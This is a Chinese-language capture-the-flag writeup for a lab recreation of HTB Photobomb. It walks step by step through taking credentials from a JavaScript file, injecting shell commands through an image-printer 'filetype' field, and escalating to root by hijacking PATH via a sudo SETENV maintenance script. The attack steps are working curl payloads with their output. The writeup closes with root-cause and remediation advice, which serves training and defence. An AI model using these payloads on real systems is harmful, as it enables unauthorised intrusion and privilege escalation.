# Maintenance Path — Writeup

## 1. 从靶机初始状态开始

本题必须从刚启动的靶机开始。不要假设已经拿到 wizard Shell，也不依赖其他 Challenge 的完成状态。以下命令均在攻击沙箱中执行：

~~~bash
$ TARGET_IP=10.10.10.10
$ TARGET="http://$TARGET_IP"
$ AUTH='pH0t0:b0Mb!'
$ PHOTO='voicu-apostol-MWER49YaD-M-unsplash.jpg'
$ nmap -sC -sV -p 22,80 "$TARGET_IP"
~~~

访问首页并检查打印入口：

~~~bash
$ curl -i "$TARGET/"
HTTP/1.1 200 OK
$ curl -i "$TARGET/printer"
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Basic realm="Photobomb Printer"
~~~

打印页面需要 HTTP Basic Authentication。检查首页加载的 JavaScript，寻找页面本身暴露的技术支持线索：

~~~bash
$ curl -sS "$TARGET/photobomb.js"
~~~

脚本中包含技术支持账号信息。使用该凭据访问打印页面：

~~~bash
$ curl -i -u "$AUTH" "$TARGET/printer"
HTTP/1.1 200 OK
~~~

## 2. 通过正常打印请求确认处理流程

先提交一次正常图片转换请求，确认应用实际调用 ImageMagick 并返回生成的图片：

~~~bash
$ curl -sS -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=jpg" \
    --data-urlencode "dimensions=300x200" \
    "$TARGET/printer" -o /tmp/photobomb-normal.jpg
$ file /tmp/photobomb-normal.jpg
~~~

当前 Sinatra 路由对 filetype 使用前缀匹配，随后将该值拼接进输出文件名和传递给 system() 的命令字符串。合法的 jpg 前缀后面仍可以包含 shell 元字符，因此命令分隔符会被 shell 解释。

先通过 id 确认执行身份。将输出写入应用公开的静态目录，再通过 HTTP 读取：

~~~bash
$ ID_PAYLOAD='jpg; /usr/bin/id > public/ui_images/identity-proof.txt;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$ID_PAYLOAD" \
    --data-urlencode "dimensions=777x555" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/identity-proof.txt"
uid=1000(wizard) gid=1000(wizard) groups=1000(wizard)
~~~

这证明命令以 wizard 身份执行。整个过程通过 HTTP 完成，没有预先建立目标 Shell。

## 3. 检查 sudo 授权

通过同一个命令执行入口运行 sudo -n -l，并将输出保存到静态目录：

~~~bash
$ SUDO_PAYLOAD='jpg; /usr/bin/sudo -n -l > public/ui_images/sudo-rules.txt 2>&1;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$SUDO_PAYLOAD" \
    --data-urlencode "dimensions=1000x1500" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/sudo-rules.txt"
~~~

关注输出中的授权规则：

~~~text
(root) SETENV: NOPASSWD: /opt/cleanup.sh
~~~

这表示 wizard 可以免密以 root 身份执行指定的维护脚本，并且 sudoers 规则允许设置环境变量。SETENV 是后续 PATH 利用的关键条件。

## 4. 检查维护脚本和 Bash 配置

先读取维护脚本，确认它实际调用了哪些外部程序：

~~~bash
$ CLEANUP_PAYLOAD='jpg; /bin/cat /opt/cleanup.sh > public/ui_images/cleanup.sh;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$CLEANUP_PAYLOAD" \
    --data-urlencode "dimensions=1000x1501" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/cleanup.sh"
~~~

关键代码：

~~~bash
cd /home/wizard/photobomb
...
find source_images -type f -name '*.jpg' -exec chown root:root {} \;
~~~

脚本使用 find 的相对名称，而不是 /usr/bin/find 这样的绝对路径。它会根据当前 PATH 搜索实际执行的程序。

再检查脚本加载的 Bash 配置：

~~~bash
$ BASHRC_PAYLOAD='jpg; /bin/cat /opt/.bashrc > public/ui_images/opt-bashrc.txt;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$BASHRC_PAYLOAD" \
    --data-urlencode "dimensions=1000x1502" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/opt-bashrc.txt"
~~~

配置中包含：

~~~bash
enable -n [ # ]
~~~

它会禁用 Bash 内建的 [，使该命令也需要通过 PATH 查找。本题的提权利用直接针对维护脚本中的 find。

## 5. 利用 PATH Hijacking 执行 root 命令

现在已经确认：

- wizard 可以通过 sudo 免密运行 /opt/cleanup.sh。
- sudoers 允许设置 PATH。
- 维护脚本会在 /home/wizard/photobomb 目录中调用相对名称 find。
- 该目录由 wizard 控制，因此可以在其中放置同名程序。

构造一个名为 find 的脚本。它会在执行时记录自身身份，并读取 Root Flag。随后将应用目录放在 PATH 首位，通过原本授权的维护脚本执行它：

~~~bash
$ ROOT_PAYLOAD=$(cat <<'PAYLOAD'
jpg; printf '%s\n' '#!/bin/sh' '/usr/bin/id > /home/wizard/photobomb/public/ui_images/root-proof.txt' '/bin/cat /root/root.txt >> /home/wizard/photobomb/public/ui_images/root-proof.txt' > /home/wizard/photobomb/find; chmod 0755 /home/wizard/photobomb/find; /usr/bin/sudo -n PATH=/home/wizard/photobomb:/usr/bin:/bin /opt/cleanup.sh > /home/wizard/photobomb/public/ui_images/sudo-output.txt 2>&1;#
PAYLOAD
)
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$ROOT_PAYLOAD" \
    --data-urlencode "dimensions=150x100" \
    "$TARGET/printer"
~~~

读取执行证明：

~~~bash
$ curl -fsS "$TARGET/ui_images/root-proof.txt"
uid=0(root) gid=0(root) groups=0(root)
TTP{...}
~~~

输出中的 UID 0 证明自定义 find 已在 root 上下文中执行。后续内容是从 /root/root.txt 读取的当前实例 Root Flag。将 TTP{...} 替换为本次靶机实际返回的值，不要把占位符提交为答案。

打印请求本身可能返回错误，因为注入后的 filetype 不再对应正常图片输出文件名。应以随后读取到的 root-proof.txt 和其中的 UID 0 结果判断提权是否成功。

如果没有生成 root-proof.txt，可读取维护脚本的标准输出和错误信息：

~~~bash
$ curl -fsS "$TARGET/ui_images/sudo-output.txt"
~~~

## 6. 漏洞根因与修复建议

本题的本地提权由 sudo 授权与脚本命令查找方式共同造成：

1. sudoers 允许 wizard 免密执行 root 维护脚本，并开放 SETENV。
2. 维护脚本在低权限用户可写的工作目录中使用相对名称调用 find。
3. 调用者可以控制 PATH，使 root 脚本执行低权限用户放置的同名程序。

修复建议：

- 高权限脚本调用外部程序时使用固定绝对路径。
- 删除不必要的 SETENV 授权，保留 sudo 的环境重置与安全 PATH。
- 不要让 root 脚本在普通用户可写目录中解析可执行文件。
- 将维护脚本、配置和工作目录置于 root 所有且低权限用户不可写的位置。
- 同时修复前置 Web 命令注入，避免把用户输入拼接到 shell 命令字符串。

## 当前实现与原题的差异

当前 TTP Lab 使用 Alpine、Ruby/Sinatra、Nginx、ImageMagick 和 OpenSSH 构建单容器环境。原题公开资料记录的是 Ubuntu 主机；当前版本并不声称持有原题未公开的 Sinatra 源码。

本题通过 HTTP 将目标命令的输出写入应用现有静态文件目录，避免要求玩家先建立反向 Shell。命令仍由目标主机上的真实进程执行，sudo 规则、Bash PATH 查找和文件权限均来自当前镜像。

## 参考资料

- 0xdf， [HTB: Photobomb](https://0xdf.gitlab.io/2023/02/11/htb-photobomb.html)：原题 sudo SETENV、cleanup.sh 与 PATH Hijacking 分析。
- [sudoers(5)](https://man7.org/linux/man-pages/man5/sudoers.5.html)
- [Bash Reference Manual — Command Search and Execution](https://www.gnu.org/software/bash/manual/bash.html)
